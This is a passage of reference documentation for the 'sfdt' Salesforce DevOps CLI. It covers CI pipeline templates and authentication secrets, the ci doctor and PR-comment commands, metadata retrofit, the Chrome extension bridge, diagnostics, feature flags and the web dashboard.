| `--snapshot <name>` | `scratch` only, optional: create the scratch org from this Dev Hub snapshot (`sf org create scratch --snapshot <name>`) instead of the definition file. No definition file is passed: the Salesforce CLI refuses a snapshot together with `edition`, `features`, `orgPreferences`, `settingsPath`, `releaseVersion` or `sourceOrg`, which a standard definition file sets, and the snapshot already carries the org's shape. `--definition-file` with `--snapshot` is refused. Create the snapshot first with `sf org create snapshot`; check that your Dev Hub offers snapshots before relying on it. Without the flag the pipeline is unchanged |
| `--pr-comment` | `deploy` only, opt-in: the validation runs `sfdt deploy --smart --dry-run --pr-comment`, so its result reaches the pull request as one comment updated on every push. GitHub uses the job token (`GH_TOKEN: ${{ github.token }}` on the step, `pull-requests: write`; pull requests from forks get a read-only token, so there the comment is skipped with a warning). Azure maps `SYSTEM_ACCESSTOKEN: $(System.AccessToken)` into the step. GitLab needs a masked `SFDT_GITLAB_TOKEN` variable and Bitbucket a secured `SFDT_BITBUCKET_TOKEN` variable (see `sfdt pr comment`); the template header names them. A failed comment never fails the validation |
| `--code-analyzer-action` | GitHub `deploy` only: also run Salesforce's official Code Analyzer action, `forcedotcom/run-code-analyzer@v2`, beside the sfdt SARIF upload. It writes a job summary, sets per-severity counts as step outputs, uploads the results as an artifact and posts a pull request review; the workflow gains `pull-requests: write`. Both scans stay non-blocking |

**Agent test gate (`--type agent-test`).** The pipeline signs in to the org (JWT by default, as for every pipeline type; see Authentication below), runs `sf agent activate --api-name <agent> --version <n>`, then `sfdt agent-test --spec <spec> --wait 30 --resume-attempts 2 --threshold 100 --reruns 2 --junit <dir>`, and hands the JUnit file to the provider (GitHub artifact and a PR comment, GitLab test report, Azure Tests tab, Bitbucket test reporting). The GitHub and GitLab pipelines run one at a time per org within a repository, since an org allows at most 10 agent test runs in progress. On GitHub the concurrency group has `queue: max`: up to 100 more runs wait, a run that arrives when the queue is full is cancelled, and GitHub starts them in the order they began to wait but does not guarantee that order. GitHub refuses `queue: max` together with `cancel-in-progress: true`. The GitHub Enterprise Server documentation does not list `queue`; if your server rejects the workflow, remove that line, and a waiting run is then cancelled when a newer one arrives. The agent and its test must already be deployed to the org. Salesforce documents agent testing as available in sandboxes, so point the pipeline at a sandbox with Agentforce enabled (and `SFDX_INSTANCE_URL` at `https://test.salesforce.com` or its My Domain URL). Any of `--agent`, `--agent-version` or `--spec` not given is written as a `YOUR_AGENT_*` placeholder, with a warning, and the pipeline fails until it is edited. Not available with `--runner action`.

**Authentication.** Templates reference secrets by name only; they never contain a value.

- **`jwt` (the default):** the JWT bearer flow with a connected app or external client app and a
  certificate. Secrets: `SFDX_CONSUMER_KEY`, `SFDX_JWT_SECRET_KEY` (the private key contents, not a
  path), `SFDX_USERNAME`, and optionally `SFDX_INSTANCE_URL`. Nothing in these secrets expires on
  its own except the certificate.
- **`sfdx-url`:** one `SFDX_AUTH_URL` secret (get it with `sf org auth show-sfdx-auth-url`). Still
  supported, but an auth URL stores a refresh token. If it came from the Salesforce CLI's default
  app, Salesforce ends the token after 30 days without use, so a pipeline that runs less often
  stops signing in. If it came from an app with Refresh Token Rotation, which Salesforce enforces
  for new apps that use refresh tokens, the token works only once, so it cannot be used for a
  pipeline. `sfdt ci init` prints a warning when it generates an `sfdx-url` pipeline and writes it
  into the file's header.

**Evidence archive pipelines** (`--type archive`) run `sfdt audit archive --notify --json` every day and
carry the archive from run to run. Keep the schedule daily. The archive is personal data (see
[the evidence archive](#the-evidence-archive-archive)), so look at who can open it first. `ci init` prints
a warning about it, which `--json` has in `warnings`:

| Provider | How the archive reaches the next run | Kept | Who can open it |
|---|---|---|---|
| GitHub | The workflow downloads the newest artifact of the same branch and repository. If that fails, the job stops, so the history is not replaced by an empty one | 90 days per artifact | Everyone who can read the repository. Not for a public repository |
| GitLab | The job cache, which GitLab does not guarantee. When it is gone the job starts a new archive and still succeeds; with a committed baseline the `regression` check warns. The artifact is the copy to restore from | 90 days per artifact | Developer role and up; jobs with a job token too |
| Azure | The artifact of the newest run on the branch that stored one. If that fails, the job stops. The first run has nothing to restore: set the pipeline variable `SFDT_ARCHIVE_FIRST_RUN` to `true` for that one run, then delete it | The pipeline's retention | Everyone who can view the pipeline's runs. Not for a public project |
| Bitbucket | The repository's Downloads, only with a secured `SFDT_BITBUCKET_TOKEN` (repository write). Without it every run starts a new archive | Until deleted; pipeline artifacts 14 days | Everyone who can read the repository. Not for a public repository |

Every template restores and stores the folder `sfdt audit archive` writes to: `<logDir>/evidence-archive`,
relative to the project root, with `logDir` as it is when the file is generated (`logs/evidence-archive`
by default). Generate the file again after you change `logDir`. `ci init --type archive` writes no file
when `logDir` leads outside the project, because a pipeline can only carry a folder of its checkout from
run to run, or when the folder's path holds anything but letters, digits, `.`, `_`, `-` and `/`, or starts
with `-`.

There is one file per day, so an older artifact can be unpacked into that folder to get its
days back. A pipeline paused for longer than the artifact is kept loses its history. The templates'
restore and store commands for GitHub and Bitbucket are tested with stand-ins for `gh` and `curl`; none
of the four was run on its provider yet. `--runner action` does not offer this type.

**Org backup pipelines** (`--type backup`) run `sfdt monitor backup --commit --push --notify` on the `--cron`
schedule, so the branch `sfdt-backup/<org>` gets a commit for every run that finds a change (see **A git history
of the org** under [`sfdt monitor`](#sfdt-monitor)). Everyone who can read the repository can read the
configuration of the org on that branch; `ci init` prints a warning about it. The job needs to push:

| Provider | Permission for the push | You set by hand | Two runs at once |
|---|---|---|---|
| GitHub | `contents: write` for the job token, nothing else | Nothing | Prevented by `concurrency` |
| GitLab | The job token | **Settings > CI/CD > Job token permissions > Allow Git push requests to the repository** (off by default). The owner of the schedule must be allowed to push | Prevented by `resource_group` |
| Azure | The build service, through `persistCredentials` | **Contribute** and **Create branch** for `<project> Build Service (<organization>)` in the repository's security settings | Not prevented. The later push compares with the new state of the branch again |
| Bitbucket | The pipeline's own access | Nothing | Prevented by `concurrency-group` |

A branch rule that covers `sfdt-backup/*` must let the job push. None of the four was run on its provider yet.
`--runner action` does not offer this type.

**Scratch-org pipelines and External Client App Dev Hubs.** With `--type scratch` the secret
belongs to the Dev Hub. When the Dev Hub is authorised through an External Client App, scratch org
signup cannot copy that app into the new org and `sf org create scratch` fails with signup error
`C-1016`. Salesforce's workaround is to sign up through its built-in `PlatformCLI` app by setting
`SF_SCRATCH_SIGNUP_CONNECTED_APP=PlatformCLI` and
`SF_SCRATCH_SIGNUP_CALLBACK_URL=http://localhost:1717/OauthRedirect` for that step. Every
generated scratch template carries both lines, commented out, on its create step (an `env:` block
on GitHub and Azure, `export` lines on GitLab and Bitbucket): uncomment them for such a Dev Hub.

Projects created by `sfdt init` get `"ci": { "authMethod": "jwt" }`. A project whose config already
says `"sfdx-url"` keeps it; pass `--auth jwt` or change the key to move.

---

### sfdt ci doctor

Check the sign-in a pipeline depends on, which otherwise breaks silently. Run it as a pipeline step
with the same secrets mapped in as the sign-in step (it reads them from the environment by name and
never prints them), or locally with those variables set. `sf doctor` checks the Salesforce CLI
install; this checks the pipeline's credentials.

```bash
sfdt ci doctor                                   # every secret found in the environment
sfdt ci doctor --auth jwt --cert certs/server.crt
sfdt ci doctor --no-login --json                 # static checks only
```

| Check | What it does | Worst status |
|---|---|---|
| CI secret | Finds `SFDX_AUTH_URL` and/or `SFDX_CONSUMER_KEY` + `SFDX_JWT_SECRET_KEY` + `SFDX_USERNAME`; names a missing JWT variable | warn |
| SFDX auth URL secret | Flags an `SFDX_AUTH_URL` secret: its refresh token ends after 30 days without use, or after one use if the app has Refresh Token Rotation on. Warns, never fails | warn |
| Sign-in | Runs `sf org login sfdx-url` (auth URL through stdin) or `sf org login jwt` (key in a `0600` temp file, `SFDX_INSTANCE_URL` or `https://login.salesforce.com`) exactly as the generated pipelines do, in a throwaway home directory that is removed afterwards (sf telemetry is off for that run, so nothing writes to it later). It does not log out. A secret Salesforce rejects fails, with sf's reason; a sign-in that cannot reach Salesforce (`fetch failed`, DNS or connection errors) is an `error`: the secret was not tested | fail |
| JWT certificate | With `--cert <file>`: fails when the certificate has expired or does not match `SFDX_JWT_SECRET_KEY`, warns when it expires within 30 days. Skipped without `--cert` | fail |
| External Client App Dev Hub variables | `SF_SCRATCH_SIGNUP_CONNECTED_APP` and `SF_SCRATCH_SIGNUP_CALLBACK_URL`: warns when only one is set or one is empty | warn |
| Salesforce CLI Node floor | Warns when the Node that runs `sf` (or this job's Node) is outside `^22.20.0 \|\| >=24.5.0`, the range Salesforce CLI 2.162.7 and later declare | warn |
| Plugin trust prompts | Reads the project's pipeline files and warns about `sf plugins install` of a non-Salesforce plugin that is not allow-listed (`sf plugins trust allowlist add --name <plugin>` or `unsignedPluginAllowList.json`): if it is unsigned, the install asks for trust and a non-interactive job stops there | warn |

**Options:**

| Option | Description |
|---|---|
| `--auth <method>` | Check only this method's secret: `jwt` or `sfdx-url` (default: every secret found) |
| `--cert <file>` | The JWT certificate (PEM) uploaded to the connected app or external client app |
| `--no-login` | Skip the sign-in attempt |
| `--json` | Emit `{ ok, results: [{ id, name, status, detail }] }` in the JSON envelope |

Status is `ok`, `warn`, `fail`, `error` (a check could not run or complete, such as no `sf` on the
path or no network route to Salesforce) or `skip`. The command exits 1 only when a check fails.
Secret values (`SFDX_AUTH_URL`, `SFDX_JWT_SECRET_KEY`, `SFDX_CONSUMER_KEY`, `SFDX_USERNAME`) are
replaced with `<redacted>` in every detail. The sign-in has the same effect on the stored
secret as one pipeline run.

**Faster JWT login.** With `--auth jwt` every template sets `SF_SKIP_SCRATCH_ORG_CHECK=true` on the
`sf org login jwt` step. The Salesforce CLI then skips its post-login check for whether the org is a
scratch org; the org a pipeline logs in to (a Dev Hub or a target org) never is.

**Quality step runtimes.** The `deploy` templates run `sfdt quality` before the validation. Code
Analyzer v5's pmd, cpd and sfge engines need Java 11 or later and its flow engine needs Python 3.10
or later. On GitLab and Bitbucket with the default `npx` runner the job runs on the `node` image, so
the template installs `default-jre-headless` and `python3` with `apt-get` right before the quality
step; a failed install prints a message and the job goes on (the quality step stays advisory). With
`--runner docker` nothing is installed: the sfdt image already carries both runtimes. GitHub and
Azure hosted Ubuntu runners have Java and Python preinstalled.

---

### sfdt ci describe

Print the project's pipeline rules in one read-only document, so an agent or a pipeline step reads
them instead of parsing `.sfdt/` itself. It reads the project config and checks which sfdt pipeline
files exist; it never reads secret values and never contacts an org.

```bash
sfdt ci describe          # summary for the terminal
sfdt ci describe --json   # the full description in the JSON envelope
```

| Field | Content |
|---|---|
| `project` | `name`, `defaultOrg`, `defaultBranch`, `sourceApiVersion`, `packageDirectories` |
| `targets` | One entry per environment in `.sfdt/environments.json`: `name`, `orgAlias`, `coverageThreshold`, `timeout`, `parallelTests` |
| `gates` | `coverageThreshold`, `keyClasses`, `preflight` and `smartDeploy` settings (from `deployment`), and whether the quality baseline (`.sfdt/quality-baseline.json`) is present |
| `ci` | `authMethod`, `environment`, `runner` (from `ci`) and the names of the secrets the auth method needs |
| `release` | `manifestDir`, `manifestLayout`, `changelogDir`, `releaseNotesDir` |
| `pipelines` | The files `sfdt ci init` writes by default that exist: `.github/workflows/sfdt-<type>.yml` and `.sfdt/ci/<provider>-<type>.yml` |

Outside an sfdt project (no `.sfdt/`) it fails with the usual "run `sfdt init`" error, as an error
envelope under `--json`.

---

### sfdt pr comment

Render the latest org-health snapshot to markdown and post it to the current pull request (merge request on GitLab). It works on the four git hosts `sfdt ci init` generates pipelines for: GitHub through the `gh` CLI, and GitLab, Azure DevOps and Bitbucket Cloud through their REST APIs from inside a CI job.

```bash
sfdt pr comment --type audit
sfdt pr comment --type monitor --pr 42
sfdt pr comment --type deploy        # after sfdt deploy --smart
sfdt pr comment --type test          # after sfdt test
sfdt pr comment --type coverage      # after sfdt coverage
sfdt pr comment --type quality       # after sfdt quality --gate
sfdt pr comment --body "Deploy validated cleanly."
sfdt pr comment --file ./report.md --sticky-key release-notes
```

`--type` does not post a saved result that is committed to git, because a branch could have written it. Keep the `logs` folder in `.gitignore`.

Each `--type` renders what the matching command saved in the log directory:

| Type | Source |
|---|---|
| `monitor`, `audit` | `logs/monitor-latest.json`, `logs/audit-latest.json` |
| `deploy` | `logs/deploy-summary-latest.json`, written by every `sfdt deploy --smart` run that calls `sf project deploy`, when that command has ended (validation or deploy, outcome, whether Salesforce completed it, a failed advisory gate, a failed agent release, org, the deploy job id, its org and the advisories read from it, which `sfdt preflight` gates on, delta, test level). A run that has nothing to deploy, or that stops before that call (a git error, an invalid config such as one without `defaultOrg`, or, in a real deploy, a failed preflight step: with `--dry-run` preflight is printed, not run), writes nothing: the file of the earlier run stays |
| `test` | the newest `sf apex run test --json` result under `logs/test-results/` (counts, coverage of the run, failing tests). An `sfdt test` run writes one file. The batch files of a run made by an older sfdt (`batch_<n>_<timestamp>.json`) are still added up; a batch file that cannot be read is named in the comment, and the run is then not reported as passed. With more than one batch only org-wide coverage is shown |
| `coverage` | `logs/coverage-latest.json`, written by `sfdt coverage` (org-wide against the threshold, the weakest classes) |
| `quality` | `logs/quality-gate-latest.json`, written by `sfdt quality --gate` |

**One comment per type.** A `--type` comment starts with a hidden marker (`<!-- sfdt-pr-comment:<type> -->`)
and the next run updates that comment instead of adding a new one. `--body` and `--file` add a new
comment unless you pass `--sticky-key <key>`; `--no-sticky` always adds one. Only a comment written by
the identity that is posting, whose body starts with the marker, is updated: a comment by anyone else
is never edited, even one that starts with or quotes the marker (maintainers may edit other people's
comments, so the host would allow it). The posting identity comes from GitHub's `viewerDidAuthor`,
GitLab's `GET /user`, Azure DevOps' `_apis/connectionData` and Bitbucket's `GET /2.0/user`. When it
cannot be read, or the edit fails, nothing is edited and a new comment is posted.

**Options:**

| Option | Description |
|---|---|
| `--type <kind>` | Render and post the latest `monitor` (default), `audit`, `deploy`, `test`, `coverage` or `quality` result |
| `--sticky-key <key>` | Keep one comment for this key (lowercase letters, digits, hyphens). Default for `--type`: the type |
| `--no-sticky` | Always add a new comment |
| `--body <md>` | Post a literal markdown body instead of a snapshot |
| `--file <path>` | Post the contents of a markdown file |
| `--pr <n>` | Target PR or merge request number (defaults to the PR for the current branch on GitHub, or the CI job's own PR variable elsewhere). Only a bare number is accepted |
| `--host <name>` | `github`, `gitlab`, `azure` or `bitbucket`. Defaults to the host of the CI job (`GITLAB_CI`, `TF_BUILD`, `BITBUCKET_BUILD_NUMBER`), else `github` |
| `--json` | Print one JSON envelope on stdout. `result` has `ok`, `host`, `action` (`created` or `updated`) and, except on GitHub, `id`; a comment that was not posted is an error envelope with `ok` and `error` in `data` |

What each host needs (secrets are read from the environment by name):

| Host | Credential | PR number from |
|---|---|---|
| GitHub | `gh` installed and authenticated (`GH_TOKEN` in Actions) | the current branch |
| GitLab | `SFDT_GITLAB_TOKEN`: a project or group access token with the `api` scope. `CI_JOB_TOKEN` can only read merge request notes, so it cannot post one | `CI_MERGE_REQUEST_IID` (merge request pipelines) |
| Azure DevOps | the job's own `System.AccessToken`, mapped into the step as `SYSTEM_ACCESSTOKEN: $(System.AccessToken)`; the project's build service needs "Contribute to pull requests" | `SYSTEM_PULLREQUEST_PULLREQUESTID` |
| Bitbucket Cloud | `SFDT_BITBUCKET_TOKEN`: a repository access token with pull request write scope (Pipelines has no job token for the REST API) | `BITBUCKET_PR_ID` (pull-request pipelines) |

The body is redacted before it leaves the machine, API URLs must be `https`, redirects are refused,
and an API error reports its HTTP status only (never the response body, which could echo a token).
`sfdt deploy --smart --pr-comment` and `sfdt agent-test --pr-comment` post through the same back ends;
the deploy comment is the sticky `deploy` comment.

---

### sfdt retrofit

Retrieve a configurable metadata set from a source org, commit it, then smart-deploy it to a target org. Reuses the org-inventory + parallel-retrieve engine for the pull and the smart-deploy engine for the push. Validate-only unless `--execute` is passed.

The deploy covers the whole retrofit commit: compact layouts, list views and every other type the Salesforce metadata registry knows are in the manifest, and a changed `CustomLabels` file is deployed as the individual labels that changed (a label removed upstream is deleted in the target).

```bash
sfdt retrofit --source production --target staging
sfdt retrofit --source production --target staging --execute
sfdt retrofit --source production --pull-request
```

**Options:**

| Option | Description |
|---|---|
| `--source <alias>` | Org to retrieve metadata from |
| `--target <alias>` | Org to deploy the retrofit into |
| `--execute` | Perform a real deploy instead of a validate-only run |
| `--pull-request` | Deploy nothing: push the retrofit commit on a branch of its own and open a GitHub pull request into the current branch (see below). Not with `--target`, `--execute` or `--no-commit` |
| `--include-deletions` | Remove the local components the source org does not have, in the retrofit commit. Without it they are only reported |
| `--json` | Print one JSON envelope on stdout; progress goes to stderr. `result` has `ok`, `retrieved`, `changed`, `committed`, `deployed` (true only after a real deploy), and, when there was something to deploy, `validateOnly`, `releaseMismatch` and `deploy` (the result of [`sfdt deploy --smart --json`](#sfdt-deploy---smart)). A run that fails is an error envelope whose `data` has these fields as far as the run got |

Among other things, the run fails when no metadata type of the source org could be listed (a wrong alias, an expired login), when a batch of the retrieve failed, and when the deploy or validation fails. When only some of the types could be listed, or the Salesforce CLI does not know a type, it goes on with the rest and warns; with `--json` the warning is in `warnings`. A source org that has none of the types, or no differences, is a success.

The component list and the retrieve both name the `--source` org (`--target-org <source>`); the Salesforce CLI's own default org is not used.

**Local components the source org does not have.** A retrieve never deletes a file, so a component that was deleted in the source org stays in the project. After the retrieve, the retrofit therefore names the local components of its metadata types that the listing of the source org does not hold: `N local component(s) are not in <source>. Each was deleted there, or was never there`. A component that was never deployed to the source org looks the same as one that was deleted there, so the default removes nothing. With `--include-deletions` they are removed with `git rm` (only files that git tracks, inside the package directories) before the commit, so the retrofit commit holds the deletions and the deploy to the target carries them as destructive changes, under the same checks as any `sfdt deploy --smart`. Check the list of a run without the flag first. A component stays, and the list says why, when its folder holds other components (an object with its fields) or when git does not track all its files. With `--json` the list is `notInSource`, each entry with `type`, `name`, `removed` and, when it stays, `kept`; the key is absent when the list is empty.

The absence has to be proven by the listing. Nothing is named for a metadata type that could not be listed, for a type with a folder that could not be listed, for a folder itself, or for a standard field or object, because the org lists the custom ones only. Where the listing of a type is not known to be complete (child types such as validation rules, record types and custom labels, and types with built-in members such as layouts, quick actions, Lightning pages and apps), or where it was empty, a missing component is listed apart as not judged (`notJudged` with `--json`) and is never removed. More than 20 entries of a list are shortened on screen and whole with `--json`. A run with nothing else to retrofit then ends with `No changes in what was retrieved.` and not with `Nothing to retrofit — source matches local source.`

The retrieve runs in batches, like `sfdt pull` (see **A batch that fails** there). When batches failed, the line `Retrieved X/N component(s) from <source> (N batch error(s))` is followed by `N batch(es) had errors:` and the reason of each, up to ten. With `--json`, the result has `retrieveErrors`, a list of all the reasons; the key is absent when no batch failed. The run then fails before the commit and the deploy, because a partial retrofit would look complete. What was retrieved stays in the project, uncommitted; undo it with git before the next run (with `--pull-request` nothing stays in the project). Components left out only because the Salesforce CLI does not know their type are a warning, and the retrofit goes on without them.

The retrofit stops before it retrieves anything when a metadata source path has uncommitted changes, also with `--no-commit`, because the retrieve could overwrite them without a warning. Commit or stash them first. It also stops when git cannot answer, for example outside a git repository.

**A pull request instead of a deploy.** `sfdt retrofit --source <alias> --pull-request` commits what it retrieved on the branch `sfdt-retrofit/<alias>` of `origin` (or of the only remote) and opens a pull request into the branch you are on. It needs the GitHub CLI (`gh`), signed in; in GitHub Actions that is `GH_TOKEN` with `contents: write` and `pull-requests: write`, and the repository setting **Allow GitHub Actions to create and approve pull requests**.

- You stay on your branch, and neither your files nor the Salesforce CLI's source tracking of the project change, also when the run fails: the metadata is retrieved into a temporary checkout of your last commit, which is deleted afterwards. The retrieved files are only on the pushed branch. When a component changed both in your branch and in the org, the pull request has the org's version. No commit or push hook runs, and the commit is not signed.
- The GitHub repository comes from the address of the remote. When that is not a GitHub address, for example a mirror or an SSH alias, set `GH_REPO` to `owner/name`.
- The next run replaces the commit on that branch, and the open pull request shows the new state. It stops when the branch holds a commit that `sfdt` did not make, for example one added in the review: merge or close the pull request and delete the branch first.
- When the org has no differences any more but the pull request of an earlier run is still open, the run changes nothing and warns with its address: close it, or it brings the old changes back when it is merged.
- It also stops, before it reads the org, when your branch has commits that are not on the remote, or when an open pull request of the retrofit branch goes into another branch.
- `--include-deletions` works here too: the components are removed on the pull request's branch, and your files stay. Give the flag to every run then: each run that finds changes replaces the commit, and without the flag the new one holds no removals.
- With `--json`, `result.pullRequest` has `action` (`created`, `updated` or `unchanged`), `url`, `branch`, `base` and `sha`.

The deploy step runs the overwrite guard of `sfdt deploy --smart` against the target org, in the mode
of `deployment.smart.overwriteGuard` (there is no flag for it here). A validate-only run is never
stopped by the guard; the agent checks of `sfdt deploy --smart` (`deployment.smart.agentChecks`) stop
a validation too when the retrofit holds agent metadata with a problem. With `--execute` and `block`, a changed or unverified member stops the deploy: the exit code
is 1 and nothing is deployed, but the retrieved metadata is already committed locally. With `--json`,
`data.deployed` is `false` then, as after any failed deploy.

---

## Commands: Chrome Extension Bridge

These commands manage the SFDT for Salesforce Chrome extension's connection to the local CLI. The extension talks to sfdt over HTTP on localhost: run `sfdt ui` in your project (port 7654), then paste the bridge token from `~/.sfdt/bridge-token` into the extension's options page. See [docs/ARCHITECTURE.md](ARCHITECTURE.md) for how the bridge works.

**Which org the bridge changes.** The extension's Deploy, Rollback, Activate and Deactivate buttons ask `sfdt ui` to run `sf` against the project's `defaultOrg`. The request carries the id of the org open in the browser tab, and sfdt runs it only when `defaultOrg` is that org. It reads the org's id with `sf org display` first. When the ids differ (`ORG_MISMATCH`), or when the id or the username behind the alias cannot be read, for example because the org is not signed in (`ORG_UNVERIFIED`), nothing is deployed or changed and the extension shows the reason: for `ORG_MISMATCH` it names the alias and both org ids, for `ORG_UNVERIFIED` the alias. The deploy or flow change then runs against the username that `sf org display` reported for the alias, not against the alias, so an alias that is re-pointed while a request runs does not move the request to another org. One case is left: the Salesforce CLI reads a `--target-org` value as an alias first, so an alias spelled exactly like that username would be followed. To act on the org in the browser, set `defaultOrg` to its alias and restart `sfdt ui`. An extension older than bridge protocol 1.5 sends no org id, so its deploy and activation requests are rejected; update the extension. These four buttons work only through `sfdt ui` on localhost: the native messaging host does not run them, and the extension does not send them to it.

### sfdt extension

```bash
# Show the most recent telemetry snapshot the extension pushed
sfdt extension stats --limit 20

# Show which browsers still have the native messaging host of an older sfdt
sfdt extension status

# Remove it: the manifest, and on Windows the registry key
sfdt extension uninstall-host
```

**The native messaging host is gone.** Older versions could install it as a second way for the extension to reach
sfdt. `sfdt ui` on localhost serves everything it did, plus deploy, rollback and AI.
`sfdt doctor` warns when a browser still has the host; `status` shows which one, and `uninstall-host` removes it. In the
extension, a stored **Preferred transport** of "Native messaging host only" is read as **Auto**.

**Subcommand options:**

| Subcommand | Options |
|---|---|
| `stats` | `--limit <n>` (default 10), `--json` |
| `status` | `--json` |
| `uninstall-host` | `--browser <chrome\|edge\|brave\|chromium\|vivaldi\|all>` (default `all`), `--json` |

### sfdt doctor

End-to-end local diagnostic. The **environment** group checks that `sf`, `node`,
and `git` are present, that `.sfdt/` config is valid, that the configured AI
provider is reachable (when enabled), and that the default org is reachable
(always run, but warn-only — it never fails the command and is bounded by a
timeout). It also probes the `sf` capabilities sfdt relies on (`sf org auth show-access-token`,
`sf agent test run`, and the Code Analyzer v5 plugin) and warns with the fix when one is missing,
and it warns when the running Node.js is below or outside the Salesforce CLI's own range (22.20 on the 22 line,
24.5 on the 24 line; the Salesforce installers bundle their own Node.js). These probes only list what
`sf` offers; they never install anything or fail the command. The `sf` listings run alongside the org
check and deliver their result within the same five-second budget (counted from when the `sf --version`
check returns), even when `sf` does not stop when asked; a timeout is reported as a warning. On a timeout
doctor stops the listings and does not wait for them, so they do not keep it running after the report
(a process that `sf` itself started may outlive doctor briefly). When `sf` itself misbehaves, doctor
points you to `sf doctor` rather than duplicating its checks. The **extension** group checks the bridge, kill-switch
file, and telemetry snapshot, and warns when the native messaging host of an older sfdt is still installed. With no
flag both groups run.

```bash
sfdt doctor                 # environment + extension groups
sfdt doctor --core          # environment checks only
sfdt doctor --extension     # extension checks only
sfdt doctor --org myAlias   # check a specific org's connectivity
sfdt doctor --json          # CI-friendly structured output
sfdt doctor --port 8080     # bridge runs on a non-default port
```

All checks are read-only. The extension group asks `sfdt ui` for `/api/bridge/ping` on the configured port, checks that
`.sfdt/feature-flags.json` is well-formed when it exists, and looks for `.sfdt/telemetry-snapshot.json`.

Exits non-zero if any check fails (org connectivity never fails) — wire this into CI to detect a broken install early.
A warning leaves the exit code at 0.

In VS Code, **SFDT: Run Doctor** (and the **Doctor** entry of the Commands tree) runs
`sfdt doctor --core`. The extension-stack group is a separate entry, **SFDT: Run Doctor
(browser-extension bridge)** (`sfdt doctor --extension`), which expects `sfdt ui` to be running.

### sfdt feature-flags

Manage `.sfdt/feature-flags.json` to remotely disable specific extension features. Useful as a kill switch when a feature misbehaves in production.

```bash
sfdt feature-flags list                       # show the current kill-switch file
sfdt feature-flags disable flow-health-check  # add a feature to the kill list
sfdt feature-flags enable flow-health-check   # remove it
sfdt feature-flags clear --remove             # delete the entire kill-switch file
```

The extension reads this file through every bridge ping and stops loading any feature whose id appears in it:

```json
{ "disabled": ["canvas-search", "flow-deploy"] }
```

An entry for a tool that was merged into another one still applies for one minor release: `flow-trigger-explorer-enhancer`
switches off `trigger-conflicts`, which now contains it. When the two ids disagree, off wins, so `enable trigger-conflicts`
has no effect while the old id is in the file; enable both.

---

## Web Dashboard

The dashboard's main pages:

| Page | What it shows | Data source |
|---|---|---|
| **Dashboard** | Summary stat cards: last test run (pass/fail/coverage), preflight status, drift status | `logs/preflight-latest.json`, `logs/drift-latest.json`, `logs/test-results/` |
| **Test Runs** | Apex test history with coverage colouring; run tests from the UI | `logs/test-results/*.json` |
| **Preflight** | Per-check pass/warn/fail list; run preflight from the UI. The dependency check asks the default org what the first manifest of the Manifests page uses: its Apex, flows, Lightning components, Visualforce and custom fields are followed, and what they use outside the manifest is listed, so you can make sure the target org has it | `logs/preflight-latest.json` |
| **Drift Detection** | Filterable component table (All / Clean / Drift); run drift check from the UI | `logs/drift-latest.json` |
| **Compare** | Org comparison results: source-only, target-only, and shared components; XML diff of individual components; export source-only items as `package.xml` | `logs/compare-latest.json` |
| **Review** | AI-powered code review results for the current branch | `logs/review-latest.json` |
| **Explain** | AI-powered deployment log analysis | `logs/explain-latest.json` |
| **Release Hub** | Release manifest artifacts and release notes | `logs/release/` |
| **Manifest Builder** | Changeset-style builder: browse metadata by type (org inventory or local source), tick components (or a whole type → `*` wildcard), watch a live server-rendered XML preview, and save `rl-<name>-package.xml` — or, in destructive mode, the `rl-<name>-destructiveChanges.xml` + empty `package.xml` pair (deploy timing: `SFDT_DESTRUCTIVE_TIMING`, see `docs/ENV-VARS.md`). Selections persist per org. For the local source, the type list and the members come from the Salesforce metadata registry: every type present in the source path is offered, with members named as in `package.xml`. | `/api/manifest/discover-org` (cached by `logs/scan-latest.json`), `/api/manifest/types`, `/api/manifest/discover`, `/api/manifest/render`, `/api/manifest/save` |
| **SOQL Console** | The `sfdt soql` family as a page: search sObjects and browse fields/relationships, validate a query (local checks + org `LIMIT 0` round-trip), fetch query plans (never executed), and run SOQL/SOSL with the configured row bound (`soql.defaultLimit` clamped to `soql.maxLimit`, bound/truncated metadata shown). Results export as raw JSON or the runner-shaped CSV — same engine as the CLI (`soql-runner.js`), no logic reimplemented. Deep-linkable at `/soql`. | `/api/soql/sobjects`, `/api/soql/describe`, `/api/soql/relationships`, `/api/soql/validate`, `/api/soql/plan`, `/api/soql/query`, `/api/soql/sosl` |

**Live command runner:** The Test Runs, Preflight, and Drift pages each have a "Run" button that triggers the corresponding shell script via a Server-Sent Events stream. Output appears line-by-line in the UI in real time, the same as running the CLI command directly.

**AI Chat drawer:** The toolbar includes an "Ask AI" button that opens a sliding chat panel. Pages with relevant output (Review, Explain, Drift, Preflight) pre-fill the chat with that context so you can ask follow-up questions without copy-pasting.

**Compare page workflow:**
1. Select a source (local or an org alias) and a target org.
2. Click "Compare" — the page calls `POST /api/compare` and shows the diff inventory.
3. Filter by status (`source-only`, `target-only`, `both`).
4. Click any component in the "both" list to view a side-by-side XML diff.
5. Select source-only components and export them as `package.xml`.

---

## Drift vs Compare: choosing the right tool

These two commands are often confused. Here is when to use each:

| Question | Tool |
|---|---|
| "Has anyone changed metadata in the org directly without committing it?" | `sfdt drift` |
| "What metadata exists in one org but not the other?" | `sfdt compare` |
| "I want to know if my local source is the authoritative version of what's deployed" | `sfdt drift` |
| "I want to know what needs to be deployed to bring a sandbox up to par with production" | `sfdt compare` |
| "I want to generate a deployment manifest of what's missing from the target" | `sfdt compare --output missing.xml` |

**`sfdt drift`** runs `scripts/new/drift.sh` which performs a deep per-component diff between the local source files and the org's deployed state. It tells you which components have content differences.

**`sfdt compare`** uses `org-inventory.js` to enumerate all metadata *members* in both sides and produces a set difference: which members exist only in source, only in target, or in both. It compares presence; with `--content` (or **Compare content** on the dashboard's Compare page) it also compares the files of the members both sides hold.

---

## Common workflows

### Deploy a feature branch to sandbox

```bash
git checkout feature/my-feature
sfdt changelog check          # verify changelog is up to date
sfdt preflight                 # validate branch
sfdt test                      # run Apex tests
sfdt manifest                  # generate package.xml from git diff vs main
sfdt deploy                    # deploy (runs preflight again internally)
sfdt smoke                     # post-deploy smoke tests
```

### Prepare a production release

```bash
git checkout main
git merge --no-ff feature/my-feature
sfdt changelog generate        # AI-generate CHANGELOG entries from git log
sfdt changelog release 1.5.0   # move [Unreleased] → [1.5.0]
sfdt release 1.5.0             # generate manifests, release notes, commit, tag, optional deploy, push
sfdt notify release-created --version 1.5.0
```

### Investigate a failed deployment

```bash
sfdt explain                   # analyze the newest deploy log or deploy-history entry
# or pipe directly:
sf project deploy start ... 2>&1 | sfdt explain --from-stdin
```

### Audit what's in production that isn't in source

```bash
sfdt compare --source local --target production
# Open sfdt ui and go to Compare → filter by "target-only"
```

### Promote sandbox changes to production

```bash
